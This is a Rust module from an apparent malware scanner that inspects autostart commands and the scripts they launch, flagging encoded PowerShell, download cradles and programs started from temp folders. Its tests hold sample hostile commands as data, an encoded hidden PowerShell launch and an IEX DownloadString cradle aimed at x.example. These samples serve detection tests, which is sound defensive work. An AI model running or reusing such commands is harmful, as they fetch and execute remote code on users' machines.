//! Analysis of command lines found in persistence locations (Run keys,
//! scheduled tasks, startup items) and running processes. Commands are only
//! *read*; nothing found here is ever executed.

use gitshield_core::{
    Category, Cleanup, Confidence, DetectionMethod, Finding, Resource, ResourceKind, Severity,
};
use gitshield_engine::{Engine, FileInput, Target};
use std::path::{Path, PathBuf};

/// Expand `%VAR%` references using the current environment.
pub fn expand_env(s: &str) -> String {
    let mut out = String::with_capacity(s.len());
    let mut rest = s;
    while let Some(start) = rest.find('%') {
        out.push_str(&rest[..start]);
        let after = &rest[start + 1..];
        match after.find('%') {
            Some(end)
                if end > 0
                    && after[..end]
                        .chars()
                        .all(|c| c.is_ascii_alphanumeric() || c == '_' || c == '(' || c == ')') =>
            {
                let name = &after[..end];
                match std::env::var(name) {
                    Ok(v) => out.push_str(&v),
                    Err(_) => {
                        out.push('%');
                        out.push_str(name);
                        out.push('%');
                    }
                }
                rest = &after[end + 1..];
            }
            _ => {
                out.push('%');
                rest = after;
            }
        }
    }
    out.push_str(rest);
    out
}

/// Extract the program path from a command line.
pub fn program_path(command: &str) -> Option<PathBuf> {
    let c = expand_env(command.trim());
    if let Some(rest) = c.strip_prefix('"') {
        let end = rest.find('"')?;
        return Some(PathBuf::from(&rest[..end]));
    }
    // Unquoted: take up to the first known executable extension, which copes
    // with unquoted paths that contain spaces.
    let lower = c.to_ascii_lowercase();
    for ext in [
        ".exe", ".bat", ".cmd", ".ps1", ".vbs", ".js", ".hta", ".scr", ".com", ".lnk", ".dll",
    ] {
        if let Some(i) = lower.find(ext) {
            let end = i + ext.len();
            if lower[end..].is_empty()
                || lower[end..].starts_with(' ')
                || lower[end..].starts_with(',')
            {
                return Some(PathBuf::from(&c[..end]));
            }
        }
    }
    c.split_whitespace().next().map(PathBuf::from)
}

const TEMP_MARKERS: &[&str] = &[
    "\\appdata\\local\\temp\\",
    "\\windows\\temp\\",
    "\\users\\public\\",
    "\\downloads\\",
    "\\$recycle.bin\\",
    "/tmp/",
    "/var/tmp/",
    "/dev/shm/",
];

/// True if the program lives in a world- or user-writable scratch location.
pub fn in_scratch_location(path: &Path) -> bool {
    let lower = format!("{}", path.display())
        .to_ascii_lowercase()
        .replace('/', "\\");
    let unix = format!("{}", path.display()).to_ascii_lowercase();
    TEMP_MARKERS
        .iter()
        .any(|m| lower.contains(m) || unix.contains(m))
}

/// Analyze one command line from a persistence location.
pub fn analyze_command(
    engine: &Engine,
    command: &str,
    kind: ResourceKind,
    location: &str,
    context: &str,
) -> Vec<Finding> {
    let mut out = Vec::new();
    let redacted_cmd = engine.redact(command);
    // 1. Static rules over the command text itself (encoded PowerShell, LOLBins, cradles...).
    let pseudo = "autostart-command.cmd";
    for mut f in engine.scan_file(
        &FileInput {
            rel_path: pseudo,
            bytes: command.as_bytes(),
        },
        &Target::local(),
        &|_| None,
    ) {
        f.resource = Resource::new(kind, location);
        f.title = format!("{} ({context})", f.title);
        if f.category == Category::SuspiciousCode {
            f.category = Category::Persistence;
        }
        // The command lives in the registry / task scheduler, not a file.
        f.cleanup = Cleanup::manual(
            "Remove the entry manually (Task Scheduler, Registry Editor or Startup Apps) after confirming it is not legitimate.",
        );
        f.sha256 = None;
        f.id = gitshield_core::finding::finding_id(&f.rule_id, &f.resource, context);
        out.push(f);
    }
    // 2. Program location.
    if let Some(prog) = program_path(command) {
        if in_scratch_location(&prog) {
            out.push(
                Finding::builder("GS-PERSIST-SCRATCH-LOCATION", format!("{context} starts a program from a temporary or public folder"))
                    .severity(Severity::Medium)
                    .confidence(Confidence::Medium)
                    .category(Category::Persistence)
                    .method(DetectionMethod::PlatformInspection)
                    .resource(Resource::new(kind, location))
                    .explanation("Legitimate software installs into Program Files or a per-user application folder. Programs launched at startup from Temp, Downloads or Public folders are a strong malware indicator.")
                    .evidence(redacted_cmd.clone())
                    .recommendation("Identify the program. If you do not recognize it, remove the entry and scan the referenced file.")
                    .cleanup(Cleanup::manual("Remove the startup entry manually after review."))
                    .discriminator(context.to_string())
                    .build(),
            );
        }
        // 3. The referenced file itself: signature and, for scripts, content analysis.
        if let Ok(meta) = std::fs::symlink_metadata(&prog) {
            if meta.is_file() {
                let shown = prog.display().to_string();
                let lower = shown.to_ascii_lowercase();
                let is_script = [".ps1", ".vbs", ".js", ".bat", ".cmd", ".hta", ".wsf"]
                    .iter()
                    .any(|e| lower.ends_with(e));
                if is_script && meta.len() <= 8 * 1024 * 1024 {
                    if let Ok(bytes) = std::fs::read(&prog) {
                        let name = prog
                            .file_name()
                            .map(|n| n.to_string_lossy().to_string())
                            .unwrap_or_default();
                        for mut f in engine.scan_file(
                            &FileInput {
                                rel_path: &name,
                                bytes: &bytes,
                            },
                            &Target::local(),
                            &|_| None,
                        ) {
                            f.resource.location = shown.clone();
                            f.title = format!("{} (started by {context})", f.title);
                            out.push(f);
                        }
                    }
                } else if meta.len() <= 64 * 1024 * 1024 {
                    if let Ok(h) = gitshield_core::hashing::sha256_file(&prog, 64 * 1024 * 1024) {
                        if let Some(f) = engine.check_hash(&shown, &h, &Target::local()) {
                            out.push(f);
                        }
                    }
                }
            }
        }
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn program_path_extraction() {
        assert_eq!(
            program_path(r#""C:\Program Files\App\app.exe" --min"#),
            Some(PathBuf::from(r"C:\Program Files\App\app.exe"))
        );
        assert_eq!(
            program_path(r"C:\Program Files\App\app.exe --min"),
            Some(PathBuf::from(r"C:\Program Files\App\app.exe"))
        );
        assert_eq!(
            program_path("rundll32.exe shell32.dll,Control_RunDLL"),
            Some(PathBuf::from("rundll32.exe"))
        );
        assert_eq!(program_path(""), None);
    }

    #[test]
    fn env_expansion_is_safe() {
        std::env::set_var("GITSHIELD_TEST_VAR", "X");
        assert_eq!(expand_env("%GITSHIELD_TEST_VAR%\\a"), "X\\a");
        assert_eq!(expand_env("%NOT_SET_GS_123%"), "%NOT_SET_GS_123%");
        assert_eq!(expand_env("100% sure"), "100% sure");
    }

    #[test]
    fn scratch_locations() {
        assert!(in_scratch_location(Path::new(
            r"C:\Users\a\AppData\Local\Temp\x.exe"
        )));
        assert!(in_scratch_location(Path::new(r"C:\Users\Public\svc.exe")));
        assert!(in_scratch_location(Path::new("/tmp/x")));
        assert!(!in_scratch_location(Path::new(
            r"C:\Program Files\Git\git.exe"
        )));
    }

    #[test]
    fn suspicious_autostart_commands() {
        let e = Engine::builtin().unwrap();
        let cmd = format!(
            "powershell.exe -nop -w hidden -enc {}",
            "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA"
        );
        let f = analyze_command(
            &e,
            &cmd,
            ResourceKind::RegistryValue,
            r"HKCU\...\Run\Updater",
            "Run key 'Updater'",
        );
        assert!(f.iter().any(|f| f.rule_id == "GS-SC-PS-ENCODED"), "{f:?}");
        assert!(f.iter().all(|f| !f.cleanup.available));
        let f = analyze_command(
            &e,
            r"C:\Users\bob\AppData\Local\Temp\upd.exe",
            ResourceKind::RegistryValue,
            "loc",
            "Run key 'x'",
        );
        assert!(f.iter().any(|f| f.rule_id == "GS-PERSIST-SCRATCH-LOCATION"));
        let f = analyze_command(
            &e,
            r#""C:\Program Files\Vendor\agent.exe" /background"#,
            ResourceKind::RegistryValue,
            "loc",
            "Run key 'ok'",
        );
        assert!(f.is_empty());
    }

    #[test]
    fn referenced_scripts_are_scanned() {
        let dir = tempfile::tempdir().unwrap();
        let script = dir.path().join("start.ps1");
        std::fs::write(
            &script,
            "IEX (New-Object Net.WebClient).DownloadString('http://x.example/a')\n",
        )
        .unwrap();
        let e = Engine::builtin().unwrap();
        let f = analyze_command(
            &e,
            &format!("\"{}\"", script.display()),
            ResourceKind::ScheduledTask,
            "\\Task",
            "Scheduled task 'Task'",
        );
        assert!(f.iter().any(|f| f.rule_id == "GS-SC-PS-CRADLE"
            && f.resource.location == script.display().to_string()));
    }
}
